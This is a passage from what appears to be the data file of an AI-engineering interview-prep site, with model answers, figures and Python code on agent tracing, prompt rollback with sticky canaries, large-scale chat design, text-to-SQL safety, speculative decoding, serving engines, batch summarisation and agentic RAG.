<li><b>Sampling:</b> head sampling is cheap but may drop the interesting runs; tail sampling keeps errors and slow runs at the cost of buffering.</li></ul>
<h4>Common mistakes</h4>
<ul><li>A new trace per agent, so one user request cannot be followed end to end.</li>
<li>Tracing only model calls, not tools, guards and hand-offs.</li>
<li>No prompt and model versions on spans, so incidents cannot be explained later.</li>
<li>Exporting raw prompts to a tool readable by the whole company.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 310" role="img" aria-label="Real span timings of one traced RAG request, and how agent spans nest the same way"><text class="t-b" x="360" y="20" text-anchor="middle">One real OpenTelemetry trace (M5 L8): rag.request 8,508 ms</text><text class="t-s" x="190" y="53" text-anchor="end">rag.request</text><rect class="bar-m" x="200" y="40" width="480" height="18"/><text class="t-s" x="190" y="81" text-anchor="end">retrieve.bm25</text><rect class="bar-ok" x="200" y="68" width="1" height="18"/><text class="t-s" x="206.017" y="81">0.3 ms</text><text class="t-s" x="190" y="109" text-anchor="end">retrieve.dense</text><rect class="bar-ok" x="200.056" y="96" width="21.6643" height="18"/><text class="t-s" x="227.721" y="109">384 ms</text><text class="t-s" x="190" y="137" text-anchor="end">rerank</text><rect class="bar-ok" x="221.777" y="124" width="62.567" height="18"/><text class="t-s" x="290.344" y="137">1,109 ms</text><text class="t-s" x="190" y="165" text-anchor="end">chat (Qwen) 255 in / 25 out</text><rect class="bar-ai" x="284.513" y="152" width="395.43" height="18"/><text class="t-s" x="278.513" y="165" text-anchor="end">7,009 ms</text><text class="t-b" x="360" y="200" text-anchor="middle">Multi-agent: same tree, one trace id per user request</text><rect class="n" x="14" y="216" width="160" height="60" rx="8"/><text class="t-b" x="94" y="242" text-anchor="middle">triage agent</text><text class="t-s" x="94" y="258" text-anchor="middle">span: agent.triage</text><rect class="n-ai" x="200" y="216" width="160" height="60" rx="8"/><text class="t-b" x="280" y="242" text-anchor="middle">handoff</text><text class="t-s" x="280" y="258" text-anchor="middle">reason, fields passed</text><rect class="n" x="386" y="216" width="160" height="60" rx="8"/><text class="t-b" x="466" y="242" text-anchor="middle">refunds agent</text><text class="t-s" x="466" y="258" text-anchor="middle">span per model call</text><rect class="n-ok" x="572" y="216" width="134" height="60" rx="8"/><text class="t-b" x="639" y="242" text-anchor="middle">tool span</text><text class="t-s" x="639" y="258" text-anchor="middle">issue_refund + key</text><path class="ar" d="M 174 246 L 196 246"/><path class="ar" d="M 360 246 L 382 246"/><path class="ar" d="M 546 246 L 568 246"/></svg>`, cap: "Top: the real span timings from AI Module 5, lesson 8. Bottom: the same parent-child structure extended to agents, hand-offs and tools under one trace id." },
      follow: [
        "Which attributes would you standardise? → Model id, token usage, prompt and tool versions, run id, agent name; the OpenTelemetry GenAI conventions name most of these.",
        "How do you trace a human approval that takes hours? → Close the span when the request is created, start a linked span when the decision arrives, same run id.",
        "Sampling for agents? → Keep all runs with errors, guard blocks or outlier cost; sample the rest."
      ]
    },
    {
      q: "Roll back a bad prompt change in production",
      l: "coding",
      src: "LinkedIn · 25 AI engineer problems #24",
      a: `<h4>Short answer</h4>
<p>"Make rollback a config flip, not a deploy. Prompts are immutable, versioned artefacts pinned to a model snapshot; the live version is a pointer; and every request logs which version served it. Changes pass the CI eval gate, then go to a sticky canary bucketed by a hash of the user id, with rollback criteria written before launch. When the canary crosses them, flip the pointer back: in our registry, rollback moved 5,014 canary users back to the stable prompt in about 0.9 microseconds, with nothing rebuilt."</p>
<h4>Full answer</h4>
<p><b>Why prompt changes are dangerous.</b> They fail quietly. Nothing crashes and health checks stay green; answers just change. In Module 5, lesson 7, reverting a prompt to an older version looked harmless in review and dropped correctness from 24/30 to 19/30. In Module 7, lesson 10, a "small" model change altered the answer on 4 of 4 prompts.</p>
<p><b>Before the incident: make rollback possible.</b></p>
<ul><li><b>Versioned and immutable:</b> a prompt version (with its model id, sampling settings and tool definitions) is never edited in place; a change is a new version. The registry below refuses to overwrite one.</li>
<li><b>A pointer for what is live,</b> held in config the app reads at request time, so changing it needs no build or deploy.</li>
<li><b>Logged per request:</b> prompt version and model id on every trace, so dashboards split by version.</li>
<li><b>Sticky canary:</b> hash the user id with a salt into 100 buckets; the canary gets buckets below its percentage. Module 7, lesson 10 assigned 100,000 users: 1% → 1,048, 5% → 5,037, 25% → 24,975, and growing 5% to 25% kept the original 5% in. The same user always sees the same version, so a conversation never switches assistants mid-way.</li>
<li><b>Rollback criteria written in advance:</b> for example, thumbs-down rate up 20% relative, escalations up, cost per request up 15%, or any safety-slice failure.</li></ul>
<p><b>During the incident.</b> Flip the pointer (canary off, or stable back to the previous version); verify on the per-version dashboard that traffic moved; keep the bad version deployed but unused so you can reproduce the failure; write a short incident note. Our run on 100,000 users:</p>
<pre class="snip">unit tests passed
{"users": 100000, "in_canary_5pct": 5014, "after_rollback": 0, "rollback_microseconds": 0.9}</pre>
<p><b>After.</b> Add the failing conversations to the golden set, so the CI gate catches this class of failure next time, and fix the prompt as a new version.</p>
<h4>Trade-offs</h4>
<ul><li><b>Canary size:</b> 1% limits damage but needs longer to collect enough signal; 5–10% gives signal faster.</li>
<li><b>Automatic vs manual rollback:</b> automatic is fast but can flap on noisy metrics; use it for hard signals (error rate, safety), humans for quality.</li>
<li><b>Prompts in code vs in a registry:</b> code gets review and history for free; a registry allows instant flips. Many teams keep prompts in the repo and deploy the pointer as config.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Editing a prompt in place in a dashboard, with no version and no way back.</li>
<li>Random per-request canary assignment, so users flip between versions.</li>
<li>No version on logs, so nobody can tell which prompt produced a bad answer.</li>
<li>Rollback criteria decided after seeing the numbers.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 290" role="img" aria-label="Prompt versions behind a pointer, a sticky hash canary and a rollback"><rect class="n" x="14" y="40" width="170" height="70" rx="8"/><text class="t-b" x="99" y="63" text-anchor="middle">Prompt registry</text><text class="t-s" x="99" y="79" text-anchor="middle">v4, v5 immutable</text><text class="t-s" x="99" y="95" text-anchor="middle">+ model snapshot</text><rect class="n-ai" x="220" y="40" width="200" height="70" rx="8"/><text class="t-b" x="320" y="63" text-anchor="middle">Router: hash(user)</text><text class="t-s" x="320" y="79" text-anchor="middle">bucket 0–99, sticky</text><text class="t-s" x="320" y="95" text-anchor="middle">v5 if bucket &lt; 5</text><rect class="n-ok" x="456" y="20" width="250" height="50" rx="8"/><text class="t-b" x="581" y="41" text-anchor="middle">v4 stable</text><text class="t-s" x="581" y="57" text-anchor="middle">95% of users</text><rect class="n-warn" x="456" y="90" width="250" height="50" rx="8"/><text class="t-b" x="581" y="111" text-anchor="middle">v5 canary</text><text class="t-s" x="581" y="127" text-anchor="middle">5,014 of 100,000 users</text><path class="ar" d="M 184 75 L 216 75"/><path class="ar" d="M 420 60 L 452 45"/><path class="ar" d="M 420 90 L 452 115"/><rect class="n-iq" x="220" y="170" width="486" height="60" rx="8"/><text class="t-b" x="463" y="196" text-anchor="middle">Compare by version</text><text class="t-s" x="463" y="212" text-anchor="middle">thumbs-down, escalations, cost, latency, eval sample</text><path class="ar-d" d="M 580 140 L 580 166"/><text class="t-s" x="360" y="262" text-anchor="middle">rollback() = pointer flip: 5,014 → 0 users on v5, 0.9 µs in our run; nothing is rebuilt or redeployed.</text></svg>`, cap: "Versioned prompts behind a pointer and a sticky hash canary. The canary count and rollback timing are from our run on 100,000 user ids." },
      code: [
        { t: "promptreg.py: immutable versions, sticky hash canary, promote and rollback", lang: "Python", src: String.raw`import hashlib


def bucket(user_id, salt):
    """Same user, same salt -> same bucket 0..99, so a canary is sticky."""
    return int(hashlib.sha256((salt + ":" + user_id).encode()).hexdigest()[:8], 16) % 100


class PromptRegistry:
    """Prompts are immutable versions; what is live is a pointer you can flip back."""

    def __init__(self):
        self.versions, self.stable, self.canary, self.pct, self.history = {}, None, None, 0, []

    def publish(self, version, text, model):
        assert version not in self.versions, "versions are immutable: publish a new one"
        self.versions[version] = {"text": text, "model": model}

    def start_canary(self, version, pct):
        self.canary, self.pct = version, pct

    def promote(self):
        self.history.append(self.stable)
        self.stable, self.canary, self.pct = self.canary, None, 0

    def rollback(self):
        if self.canary:                       # bad canary: stop sending anyone to it
            self.canary, self.pct = None, 0
        else:                                 # bad promotion: flip back to the previous stable
            self.stable = self.history.pop()

    def pick(self, user_id):
        if self.canary and bucket(user_id, self.canary) < self.pct:
            return self.canary
        return self.stable` },
        { t: "test_promptreg.py: stickiness, canary rollback, promotion rollback, immutability", lang: "Python", src: String.raw`import json
import sys
import time
from promptreg import PromptRegistry

USERS = ["fan-%d" % i for i in range(100_000)]


def test_canary_rollback_and_promotion_rollback():
    r = PromptRegistry()
    r.publish("v4", "Answer only; code adds the citation.", "qwen2.5-0.5b-instruct")
    r.publish("v5", "Cite inline like [doc-id].", "qwen2.5-0.5b-instruct")
    r.stable = "v4"
    r.start_canary("v5", 5)
    first = {u: r.pick(u) for u in USERS[:1000]}
    assert first == {u: r.pick(u) for u in USERS[:1000]}           # sticky
    assert 20 < sum(v == "v5" for v in first.values()) < 90         # about 5%
    r.rollback()
    assert all(r.pick(u) == "v4" for u in USERS[:1000])             # canary off
    r.start_canary("v5", 5)
    r.promote()
    assert r.pick("fan-1") == "v5"
    r.rollback()
    assert r.pick("fan-1") == "v4"                                  # flipped back
    try:
        r.publish("v5", "edited in place", "x")
        assert False
    except AssertionError as e:
        assert "immutable" in str(e)


if __name__ == "__main__":
    test_canary_rollback_and_promotion_rollback()
    print("unit tests passed")
    r = PromptRegistry()
    r.publish("v4", "a", "m")
    r.publish("v5", "b", "m")
    r.stable = "v4"
    r.start_canary("v5", 5)
    in_canary = sum(r.pick(u) == "v5" for u in USERS)
    t0 = time.perf_counter()
    r.rollback()
    rollback_us = (time.perf_counter() - t0) * 1e6
    after = sum(r.pick(u) == "v5" for u in USERS)
    res = {"users": len(USERS), "in_canary_5pct": in_canary, "after_rollback": after,
           "rollback_microseconds": round(rollback_us, 1)}
    print(json.dumps(res))
    json.dump(res, open(sys.argv[1], "w"), indent=1)` }
      ],
      follow: [
        "How fast can you detect a bad prompt? → Offline gate before launch; online, it depends on traffic: count how many canary conversations you need for the metric to move beyond noise.",
        "What if the bad version wrote data (memory, tickets)? → Rollback stops new damage only; find affected runs by version in the traces and repair them.",
        "Why salt the hash per experiment? → So the same 5% of users are not in every canary."
      ]
    },
    {
      q: "Design ChatGPT-style chat for 1M daily users",
      l: "system design",
      src: "LinkedIn · 25 AI engineer problems #25",
      a: `<h4>Short answer</h4>
<p>"Estimate first: with 1M daily users sending about 5 messages each, that's 5M messages a day and around 200 requests a second in a busy hour, and with chat history the prompts are long, so input tokens per minute and cost are the binding constraints, not servers. The design is a stateless streaming chat API, conversation storage with summarised history, a gateway for quotas, routing and provider fallback, caches for repeated questions, and safety checks on input and output. Then I'd show how routing and history summarisation bring the cost down, and how we ship changes safely."</p>
<h4>Full answer</h4>
<p><b>Clarify.</b> General assistant or grounded in our data? Text only, or files and images? Free and paid tiers? Latency target (say p95 first token under 1.5 s)? Data residency? I'll assume a general assistant with some retrieval, text only.</p>
<p><b>Estimate</b> (assumptions marked; a general chat prompt is much longer than Module 7's support-bot request because it carries history):</p>
<div class="worked">messages: 1,000,000 users × 5 messages (assumed) = 5,000,000 a day<br>peak: 15% of the day in the busiest hour (assumed) → 750,000 ÷ 3,600 ≈ 208 requests/s<br>tokens per message: 1,500 input (system prompt + summarised history, assumed) + 300 output (about 230 words at 1.32 tokens per word)<br>peak input: 208 × 60 × 1,500 ≈ 18,750,000 tokens/minute; peak output ≈ 62,500 tokens/s<br>open streams: 208 req/s × 7 s average stream (assumed) ≈ 1,458<br>cost, illustrative $3/$15 per 1M: 1,500 × 3 + 300 × 15 = $0.009 per message → ≈ $45,000 a day all on a large model; at $0.25/$1.25, $0.00075 → ≈ $3,750 a day all on a small one</div>
<p>For comparison, Module 7, lesson 11 sized a support bot for 1M <i>registered</i> fans (10% active) at the measured 429 + 29 tokens: 500,000 messages, 20.8 requests/s, about $861 a day. Daily users and long histories change the answer by two orders of magnitude, which is why you clarify first.</p>
<p><b>Request path.</b> Client opens a streaming request → stateless chat API (authentication, per-user rate limit) → load the conversation's summary and last few turns → input checks (size, PII, moderation) → exact cache for repeated questions → retrieval if grounded → gateway: per-tenant token quotas, route to a small or large model, timeout and fallback provider → stream tokens over SSE (question 22) → output checks → save the message, usage and versions. Everything before the gateway is ordinary stateless web infrastructure that scales horizontally.</p>
<p><b>Storage.</b> Conversations and messages in a database partitioned by user; a running summary per conversation so prompts do not grow without limit (question 12); attachments in object storage.</p>
<p><b>Cost levers</b> (question 6): cap history with summaries (the biggest lever here, since history dominates input), route simple messages to the small model, cache repeats, prompt-cache the static system prompt, cap output length per tier.</p>
<p><b>If self-hosting.</b> KV cache for the open streams alone, with an 8B model's 128 KiB per token: 1,458 streams × 1,800 tokens × 131,072 bytes ≈ 344 GB, so at least 7 GPUs with 56 GB free each just for KV, before throughput (question 21). Compare that with provider pricing at your real utilisation.</p>
<p><b>Ship and operate.</b> Per-version dashboards, eval gate in CI, sticky canaries and pointer rollback (question 24); trace every request (question 23); alert on p95 TTFT, 429 and fallback rates, and cost per active user.</p>
<h4>Trade-offs</h4>
<ul><li><b>Provider API vs self-host:</b> no GPU operations and elastic capacity versus control and possibly lower unit cost at high, steady load.</li>
<li><b>Longer history vs cost and latency:</b> more context helps answers and raises every request's prefill.</li>
<li><b>Routing aggressiveness vs quality:</b> measured with a router eval (question 9).</li>
<li><b>Single region vs multi-region:</b> latency and resilience versus data-residency complexity and cost.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Sizing by requests per second and ignoring tokens per minute.</li>
<li>Resending the full history on every turn.</li>
<li>No per-user quota, so one script can spend the day's budget.</li>
<li>No plan for provider outages (fallback route, graceful degradation).</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 350" role="img" aria-label="Chat for one million daily users with derived peak load and cost"><rect class="n" x="14" y="120" width="108" height="60" rx="8"/><text class="t-b" x="68" y="146" text-anchor="middle">Fan apps</text><text class="t-s" x="68" y="162" text-anchor="middle">SSE stream</text><rect class="n" x="146" y="120" width="128" height="60" rx="8"/><text class="t-b" x="210" y="146" text-anchor="middle">Chat API</text><text class="t-s" x="210" y="162" text-anchor="middle">stateless × N</text><rect class="n-ai" x="298" y="120" width="128" height="60" rx="8"/><text class="t-b" x="362" y="146" text-anchor="middle">Gateway</text><text class="t-s" x="362" y="162" text-anchor="middle">quota · route</text><rect class="n-ok" x="470" y="30" width="236" height="54" rx="8"/><text class="t-b" x="588" y="53" text-anchor="middle">Small model</text><text class="t-s" x="588" y="69" text-anchor="middle">FAQ, short answers</text><rect class="n-ok" x="470" y="120" width="236" height="54" rx="8"/><text class="t-b" x="588" y="143" text-anchor="middle">Large model</text><text class="t-s" x="588" y="159" text-anchor="middle">complex questions</text><rect class="n" x="470" y="210" width="236" height="54" rx="8"/><text class="t-b" x="588" y="233" text-anchor="middle">Backup provider</text><text class="t-s" x="588" y="249" text-anchor="middle">fallback on timeout</text><rect class="n" x="14" y="230" width="130" height="50" rx="8"/><text class="t-b" x="79" y="251" text-anchor="middle">History DB</text><text class="t-s" x="79" y="267" text-anchor="middle">summary + turns</text><rect class="n-fde" x="160" y="230" width="120" height="50" rx="8"/><text class="t-b" x="220" y="251" text-anchor="middle">Caches</text><text class="t-s" x="220" y="267" text-anchor="middle">exact + FAQ</text><rect class="n" x="296" y="230" width="130" height="50" rx="8"/><text class="t-b" x="361" y="251" text-anchor="middle">Vector index</text><text class="t-s" x="361" y="267" text-anchor="middle">policies, fixtures</text><path class="ar" d="M 122 150 L 142 150"/><path class="ar" d="M 274 150 L 294 150"/><path class="ar" d="M 426 140 L 466 60"/><path class="ar" d="M 426 150 L 466 147"/><path class="ar-d" d="M 426 160 L 466 232"/><path class="ar" d="M 180 180 L 90 226"/><path class="ar" d="M 210 180 L 218 226"/><path class="ar" d="M 250 180 L 340 226"/><text class="t-s" x="200" y="104" text-anchor="middle">≈208 req/s peak · ≈1,458 streams open</text><text class="t-s" x="360" y="310" text-anchor="middle">5,000,000 messages/day · 18,750,000 input tok/min at peak (1,500 in + 300 out per message, assumed)</text><text class="t-s" x="360" y="330" text-anchor="middle">≈$45,000/day all on the large model vs ≈$3,750/day all on the small one (illustrative prices)</text></svg>`, cap: "The request path with derived peak load and cost. Message counts, prompt length and stream duration are assumptions stated in the answer; the arithmetic follows from them." },
      follow: [
        "What breaks first at 10× load? → Provider tokens-per-minute limits and cost; then the conversation store's write rate.",
        "How do you handle a provider outage? → Gateway fallback to a second provider or a smaller model with a banner, circuit breaker on the primary.",
        "How do you keep long conversations fast? → Summarise beyond the last few turns, keep ids verbatim, and prompt-cache the stable prefix."
      ]
    },
    { q: "Design a text-to-SQL (\"chat with the warehouse\") system over hundreds of tables", l: "system design", src: "amitshekhariitbhu/ai-engineering-interview-questions (GitHub, 2025–2026) · AI System Design", a: `<h4>Short answer</h4>
<p>Route only table-shaped questions to SQL. For those, retrieve the few tables or curated views the question needs (schema linking), put their annotated schema and a few trusted example queries in the prompt, accept exactly one read-only SELECT, run it as a database user that can only read those views, with row, time and cost limits, sanity-check the result, and evaluate by execution accuracy: run the generated and the reference query and compare results, never the SQL text.</p>
<h4>Full answer</h4>
<p><b>1. Clarify.</b> Who asks (analysts or the whole company)? Which warehouse and how many tables? Must answers respect row-level permissions? What is a wrong number worth? A finance total read by the board needs a human check; an internal "how many tickets last week" does not.</p>
<p><b>2. Routing.</b> Documents answer policies; SQL answers counts, totals and rankings, which vector search can never compute. In AI Module 4, lesson 18 a router that let the 3 most similar labelled questions vote (MiniLM embeddings, no LLM call) routed 22 of 27 correctly; asking a 0.5B model for one word got 5.</p>
<p><b>3. Schema linking and a semantic layer.</b> Thousands of columns do not fit in a prompt and confuse the model. Search table and column descriptions to pick 3–5 objects, and expose curated views with clear names and documented meanings ("revenue_gbp includes VAT"): many wrong answers come from ambiguous business definitions, not syntax.</p>
<p><b>4. Prompt.</b> Annotated schema with allowed values for coded columns, plus examples from queries analysts already trust. On the lesson's 12 questions, adding column comments and one example took Qwen2.5-0.5B from 1 to 4 correct, because it stopped inventing values like <code>status = 'H'</code>.</p>
<p><b>5. Safety, in layers.</b> Treat generated SQL as untrusted input. The lesson tested four layers on a model-written <code>DELETE</code>: a single-SELECT check in code, a read-only connection, an authorizer that allows only read actions, and limits (100 rows, a step budget that interrupted a 10-million-row recursive query). In a warehouse: a SELECT-only role on the views, row-level security, statement timeouts and a bytes-scanned cap, because a full scan is billed.</p>
<p><b>6. Check the answer, not only the query.</b> The dangerous failures run without error: "0 postponed matches", "None away goals". Flag empty results, NULLs and implausible numbers; show the SQL and the row count to the user.</p>
<p><b>7. Evaluate.</b> A set of real questions with reference queries, scored by execution accuracy, split by failure type (invented column, wrong join, wrong filter, right by luck). Read a sample of passing queries too: one "correct" top-scorer query in the lesson ranked players by attendance.</p>
<h4>Trade-offs</h4>
<ul><li>Curated views cost data-team time but remove most ambiguity; raw tables are flexible and error-prone.</li>
<li>Showing the SQL builds trust with analysts and confuses business users; offer it behind a toggle.</li>
<li>Larger models write better joins but still need every safety layer.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Putting the whole schema in the prompt.</li>
<li>Relying on a keyword check or the prompt to stop writes.</li>
<li>Scoring by comparing SQL strings.</li>
<li>Forgetting that SQL bypasses the permission filters on your documents.</li></ul>`, follow: ["How do you handle a question that needs both a table and a document? → Route to both, or answer the numeric part with SQL and cite the policy chunk; log these as their own category (AI Module 4, lesson 18).", "The model keeps choosing the wrong table. → Improve table descriptions and retrieval over them, add examples for that business term, and measure schema-linking recall separately from SQL correctness.", "How do you stop prompt injection through data values? → The SQL role is read-only and limited anyway; treat returned rows as data when they go back to the model (AI Module 8, lesson 7)."] },
    { q: "What is speculative decoding, and when does it make serving faster?", l: "deep", src: "Let's Data Science · 50 LLM and AI Engineer Interview Questions for 2026", a: `<h4>Short answer</h4>
<p>A cheap drafter (a small model, extra prediction heads, or text copied from the prompt) guesses the next k tokens; the big model checks all of them in one forward pass and keeps the guesses it would have chosen itself, plus one token of its own. Output is the same as the big model alone (exactly, for greedy decoding; same distribution, with the sampling rule). It is faster only when decoding is memory-bandwidth-bound, the drafter is much cheaper than the target, and its guesses are usually accepted.</p>
<h4>Full answer</h4>
<p><b>Why it can work.</b> Decoding one token reads all the weights from memory; checking five guessed tokens reads them once too. So if most guesses are right, you get several tokens for the price of one read (AI Module 7, lesson 5).</p>
<p><b>Measured on a laptop CPU (AI Module 7, lesson 5).</b></p>
<ul><li><b>Prompt lookup</b> (copy the continuation from the prompt) on Qwen2.5-0.5B, answering by quoting a refund policy: 12.3 → 29.2 tokens/s (2.37×), 14 big-model passes instead of 64. On a free-text good-luck message with nothing to copy: 0.63×, slower, because only 3 of 208 guesses were accepted.</li>
<li><b>Draft model</b> distilgpt2 for gpt2: passes fell from 96 to 26, yet it was about 3 times slower, because the drafter (10.8 ms per token) was barely cheaper than the target (14.7 ms). Output was identical in every run.</li></ul>
<p><b>When it helps:</b> few concurrent users on bandwidth-bound hardware; predictable text (code, JSON, answers that quote retrieved context, where prompt lookup is ideal for RAG); a drafter from the same family that is many times smaller, or trained heads such as EAGLE or multi-token prediction. <b>When not:</b> large batches, where each step is already compute-bound and every rejected guess wastes real arithmetic; free-form creative text; drafters that are not much cheaper.</p>
<p><b>In production</b> you enable it in the serving engine (vLLM, SGLang, TensorRT-LLM and llama.cpp all support forms of it) and watch the acceptance rate per route, turning it off where it falls.</p>
<h4>Trade-offs</h4>
<ul><li>Lower latency per user at low load against wasted compute at high load.</li>
<li>A separate draft model costs memory; trained heads need training but share the target's state.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Claiming it changes output quality: it does not (except floating-point ties, noted in the lesson).</li>
<li>Quoting the mechanism (fewer passes) as the speed-up: the gpt2 run had 3.7 tokens per pass and still got slower.</li>
<li>Turning it on globally without measuring acceptance per workload.</li></ul>`, follow: ["Why is the output unchanged? → Every kept token is one the big model itself picked at that position; with sampling, a rejection rule keeps the big model's distribution.", "What metric do you watch? → Acceptance rate (accepted ÷ drafted) and tokens per big-model pass, per route, alongside latency at your real batch sizes.", "How does it interact with batching? → Gains shrink as batches grow, because steps become compute-bound; engines can be configured to switch it off above a batch size."] },
    { q: "Choose a serving engine for an open-weight model: vLLM, SGLang, TensorRT-LLM, llama.cpp or Ollama?", l: "system design", src: "amitshekhariitbhu/ai-engineering-interview-questions (GitHub, 2025–2026) · LLMOps", a: `<h4>Short answer</h4>
<p>Decide by hardware, model support and workload, then confirm with a load test on your own prompts. vLLM is the default on GPUs (continuous batching, paged KV cache, automatic prefix caching, wide model support). SGLang when many requests share long prefixes (agents, multi-turn chat). TensorRT-LLM when you are on NVIDIA only and need the last part of throughput. llama.cpp for CPU, edge or air-gapped single machines. Ollama for developer laptops and demos. Do not start new projects on Hugging Face TGI, which its maintainers have put in maintenance mode.</p>
<h4>Full answer</h4>
<p><b>1. Size it first (AI Module 7, lesson 5).</b> Arithmetic, not a benchmark: Qwen2.5-72B in bf16 is 145.4 GB of weights; 100 conversations of 4,000 tokens add 131.1 GB of KV cache (0.33 MB per token), so at least 4 H100s of 80 GB, with a decode ceiling around 48 tokens/s per user from memory bandwidth. That tells you whether you need tensor parallelism (multi-GPU support) before you pick an engine.</p>
<p><b>2. Match the workload (AI Module 7, lesson 6).</b></p>
<ul><li>Shared system prompts or agent loops: prefix caching matters most. In the lesson, reusing a 1,502-token prefix cut time to first token from 7,894 ms to 229 ms on CPU. vLLM's automatic prefix caching and SGLang's RadixAttention both do this.</li>
<li>Long prompts mixed with chat: chunked prefill, so one long prompt does not freeze everyone's stream.</li>
<li>Low-concurrency latency: speculative decoding support and its acceptance rate.</li>
<li>Low-bit weights: the quantization formats your hardware runs fast (lesson 7).</li></ul>
<p><b>3. Operational fit.</b> All of these expose an OpenAI-compatible HTTP server, so the client and gateway do not change. Check the metrics each engine exports (queue length, KV cache use, time to first token, tokens/s), Kubernetes deployment (AI Module 7, lesson 9) and how quickly it supports new model architectures.</p>
<p><b>4. Load test.</b> Your prompt lengths and output lengths, at increasing concurrency, plotting throughput against p95 latency. Pick the engine and settings that meet the latency target at the highest load.</p>
<h4>Trade-offs</h4>
<ul><li>TensorRT-LLM: top NVIDIA throughput, more build steps and vendor lock-in.</li>
<li>vLLM and SGLang: broad hardware and fast-moving features; pin versions and retest upgrades.</li>
<li>llama.cpp/Ollama: easy and portable, not built for many concurrent users.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Choosing from someone else's benchmark with different prompts and hardware.</li>
<li>Forgetting the KV cache in memory sizing.</li>
<li>Breaking prefix caching with a timestamp at the top of the system prompt.</li></ul>`, follow: ["What breaks prefix caching? → Anything that changes early tokens: timestamps, per-user data or reordered tools at the start of the prompt (AI Module 7, lesson 6).", "Self-host or API in the first place? → Utilisation decides: idle GPUs are expensive; AI Module 7, lesson 8 has the arithmetic.", "What is prefill-decode disaggregation? → Running prefill and decode on separate GPU pools so long prompts don't slow token streams; worth it at large scale, after simpler fixes like chunked prefill."] },
    { q: "Design a batch system that summarises 30 million insurance claims overnight", l: "system design", src: "Aced · OpenAI FDE interview guide (design round) and AICodex FDE case prompts", a: `<h4>Short answer</h4>
<p>Do the arithmetic first: "overnight" is usually impossible on normal online rate limits, so the design is shaped by throughput. Use the provider's batch API (or provisioned capacity, or a self-hosted model with a high-throughput engine), shard the claims into idempotent jobs with deterministic output keys, checkpoint progress, retry only failures, validate every summary against a schema, and evaluate a sample before the full run.</p>
<h4>Full answer</h4>
<p><b>1. Clarify.</b> Deadline (8 hours or "by Monday"?), summary format, which fields feed downstream systems, PII rules, budget, and whether claims change during the run.</p>
<p><b>2. Arithmetic (estimate, assumptions stated).</b> Say 1,500 input and 150 output tokens per claim: 45 billion input tokens. With the published Start-tier limits used in AI Module 2, lesson 11 (4,000 requests and 2,000,000 input tokens per minute), requests alone take 30,000,000 ÷ 4,000 = 7,500 minutes, about 125 hours, and tokens 22,500 minutes. So one account at that tier cannot do it overnight. Options: higher limits or provisioned throughput, the batch API (one job, results within 24 hours at about half the price, AI Module 7, lesson 3), several regions or deployments, or a smaller self-hosted model where you control throughput.</p>
<p><b>3. Pipeline.</b> Claims → shards of, say, 10,000 → a queue → workers. Each request has a deterministic id (claim id + prompt version), so a retry overwrites instead of duplicating. Workers respect a shared rate limiter (a token bucket sized from the limits, AI Module 2, lesson 11), back off with jitter on 429s, and write results with an upsert. A checkpoint table records finished shards, the pattern from Stage 2, lesson 4: checkpoint after the write, never before.</p>
<p><b>4. Quality and safety.</b> Validate each summary with a schema; repair or re-queue failures; send a stratified sample to reviewers. Run the eval on 500 claims with two prompts before spending on 30 million. Redact or tokenise PII if policy requires.</p>
<p><b>5. Operations.</b> Progress dashboard (done, failed, cost so far), a kill switch, a dead-letter queue for claims that fail three times, and a final reconciliation: every input id has exactly one output.</p>
<h4>Trade-offs</h4>
<ul><li>Batch API: cheapest and simplest, but up to 24 hours and less control over ordering.</li>
<li>Self-hosting: fixed cost and full throughput control; GPU capacity and operations are yours.</li>
<li>A smaller model is faster and cheaper; check its summaries on the eval sample first.</li></ul>
<h4>Common mistakes</h4>
<ul><li>No throughput arithmetic, so the plan cannot meet the deadline.</li>
<li>Random request ids, so retries create duplicates.</li>
<li>Running all 30 million before evaluating a sample.</li></ul>`, follow: ["What if the job dies at 60%? → Restart; finished shards are skipped from the checkpoint table, and deterministic ids make reprocessed claims overwrite, not duplicate.", "How do you control cost? → Shorter prompts, prompt caching for the shared instructions, a smaller model where the eval allows, the batch discount.", "How do you know the summaries are good? → A labelled sample scored before the run, plus random review during it; stop the job if the failure rate rises."] },
    { q: "Design an agentic RAG or deep-research agent. How is it different from standard RAG?", l: "system design", src: "amitshekhariitbhu/ai-engineering-interview-questions (GitHub, 2025–2026) · AI System Design; Let's Data Science · 50 questions for 2026", a: `<h4>Short answer</h4>
<p>Standard RAG retrieves once and answers. Corrective RAG keeps the pipeline in code but grades the retrieval and rewrites or searches again when it is weak. Agentic RAG gives the model a search tool and lets it decide when, what and how often to search, which suits multi-step research questions. Each extra loop costs calls and latency, so add it only for question types where plain RAG measurably fails, give every loop a budget, and log every query.</p>
<h4>Full answer</h4>
<p><b>Measured on 25 questions (AI Module 4, lesson 17):</b> plain RAG 17 correct, 1.00 search per question; corrective RAG with merged results 17, at 1.32 searches; corrective with a hard gate 15; an agent on Qwen2.5-0.5B only 3, because it called the search tool on 4 of 25 questions and answered the rest from nothing. Plain RAG tied or won. The lesson: earn the loop with data.</p>
<p><b>A deep-research design, when the questions need it:</b></p>
<ol><li><b>Plan:</b> split the question into sub-questions (plan-then-execute in code, AI Module 6, lesson 4), so a small model does not have to carry values between steps.</li>
<li><b>Search each part</b> with the normal hybrid search and reranker; keep the evidence with its source.</li>
<li><b>Grade:</b> is the evidence sufficient? Use a calibrated threshold on reranker scores or a validated judge.</li>
<li><b>Loop</b> with a budget: maximum searches, maximum seconds, maximum tokens, and a clean "I could not find X" when it runs out.</li>
<li><b>Synthesise</b> with citations attached by code, not typed by the model.</li></ol>
<p><b>Evaluate</b> on multi-part and informal questions from real logs, comparing correctness, searches and model calls per question against plain RAG; measure the model's tool-call rate before trusting an agent at all.</p>
<h4>Trade-offs</h4>
<ul><li>Agents handle open-ended research; fixed workflows are cheaper, testable and work with small models.</li>
<li>More searches raise recall and cost; budgets cap the cost but can cut off hard questions.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Assuming the model will search because the prompt says "always search".</li>
<li>Loops with no budget or stopping rule.</li>
